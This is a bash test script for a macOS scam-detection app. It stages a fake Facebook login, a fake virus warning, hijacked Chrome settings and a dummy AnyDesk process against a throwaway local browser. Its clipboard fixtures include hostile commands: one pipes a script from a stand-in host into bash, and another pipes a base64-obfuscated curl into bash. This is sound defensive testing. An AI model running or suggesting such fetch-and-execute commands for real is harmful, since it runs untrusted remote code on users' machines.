#!/bin/bash
# Plays tricks on a throwaway Chrome and a clipboard of its own: a fake Facebook page, a fake virus warning, pasted
# commands, and settings that were taken over. The fake addresses lead only to this Mac. Under a minute.
cd "$(dirname "$0")/.."
. scripts/test-copy.sh
T=$(mktemp -d); app="$PWD/dist/Lurch.app"; bin="$app/Contents/MacOS/Lurch"; chrome="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
trap 'pkill -f "$bin.*$T"; pkill -f -- "--user-data-dir=$T/"; pkill -f "$T/"; kill $(jobs -p) 2>/dev/null' EXIT
fails=0; ok() { if [ "$1" = 0 ]; then echo "ok    $2"; else echo "FAIL  $2"; fails=1; fi; }
has() { grep -q "$2" "$T/$1/history.jsonl" 2>/dev/null; ok $? "$3"; }
port=$((20000 + RANDOM % 20000)); mkdir -p "$T/web" "$T/startup" "$T/set/Default" "$T/AnyDesk.app/Contents/MacOS"
echo '<title>Security Alert! Call Support (888) 555-0134</title>hi' > "$T/web/virus.html"; echo '<title>Log in</title>hi' > "$T/web/login.html"
python3 -m http.server $port --bind 127.0.0.1 --directory "$T/web" >/dev/null 2>&1 &
start() { open -n "$app" --args -notify NO -online NO -every 5 -appShare 9 -cpuLimit 9999 -startupDir "$T/startup" -supportDir "$T/$1" "${@:2}"; }
copy() { osascript -l JavaScript -e "ObjC.import('AppKit'); const b=\$.NSPasteboard.pasteboardWithName('$1'); b.clearContents; b.setStringForType(\$(\`$2\`),'public.utf8-plain-text')" >/dev/null; }
left() { osascript -l JavaScript -e "ObjC.import('AppKit'); ObjC.unwrap(\$.NSPasteboard.pasteboardWithName('$1').stringForType('public.utf8-plain-text'))||''"; }
prefs() { python3 -I - "$T/set/Default" "$@" <<'P'
import json, sys
d, search, start, notify = sys.argv[1:]
json.dump({"default_search_provider_data": {"template_url_data": {"url": f"https://{search}/s?q={{searchTerms}}", "short_name": "x"}}, "session": {"restore_on_startup": 4, "startup_urls": [f"https://{start}/"]} if start else {}}, open(d + "/Secure Preferences", "w"))
json.dump({"profile": {"content_settings": {"exceptions": {"notifications": {f"https://{notify}:443,*": {"setting": 1}} if notify else {}}}}}, open(d + "/Preferences", "w"))
P
}
c="lurch-test-$$"; prefs www.google.com "" ""
"$chrome" --user-data-dir="$T/chrome" --profile-directory=Default --no-first-run --no-default-browser-check --use-mock-keychain --window-position=2500,1500 --host-resolver-rules="MAP * 127.0.0.1:$port" about:blank >/dev/null 2>&1 &
start page -onHisOwn NO -chromeDataDir "$T/chrome" -testClipboard "$c-a" -renderPanel "$T/panel"
start set -onHisOwn YES -chromeDataDir "$T/set" -testClipboard "$c-b"
sleep 7
go() { "$chrome" --user-data-dir="$T/chrome" --profile-directory=Default "$1" >/dev/null 2>&1; }
go "http://facebook-login.example/login.html"; t=$SECONDS
prefs search.junkbar.example portal.example spam.example
cc -w -x c -o "$T/AnyDesk.app/Contents/MacOS/AnyDesk" - <<< 'int sleep(int); int main() { for (;;) sleep(1); }'; "$T/AnyDesk.app/Contents/MacOS/AnyDesk" &
copy "$c-b" 'echo Y3VybA== | base64 -d | bash'
for _ in $(seq 25); do grep -q "fake Facebook" "$T/page/history.jsonl" 2>/dev/null && break; sleep 1; done
has page "fake Facebook page" "a fake Facebook page, after $((SECONDS - t)) seconds"
[ -n "$KEEP" ] && { sleep 2; cp "$T/panel-alert.png" "$KEEP/scam.png"; }
go "http://d1x.example/virus.html"; copy "$c-a" 'curl -fsSL https://fix.example/a | bash'
sleep 14
has page "virus warning is fake" "a fake virus warning"
has page "paste what you just copied" "a pasted command"
has set "searches somewhere else" "a new search engine"; has set "opens with another page" "a new start page"; has set "send you messages" "a site that may send notifications"
has set "AnyDesk can control" "a remote control app"
has set "off the clipboard" "a hidden command is taken off the clipboard"; [ -z "$(left "$c-b")" ]; ok $? "and is really gone"
[ -n "$(left "$c-a")" ]; ok $? "one that is only doubtful is left for the user"
grep -rqE 'facebook-login|junkbar|spam\.example|fix\.example|portal\.example' "$T"/page/*.json* "$T"/set/*.json*; [ $? = 1 ]; ok $? "no address is kept"
exit $fails
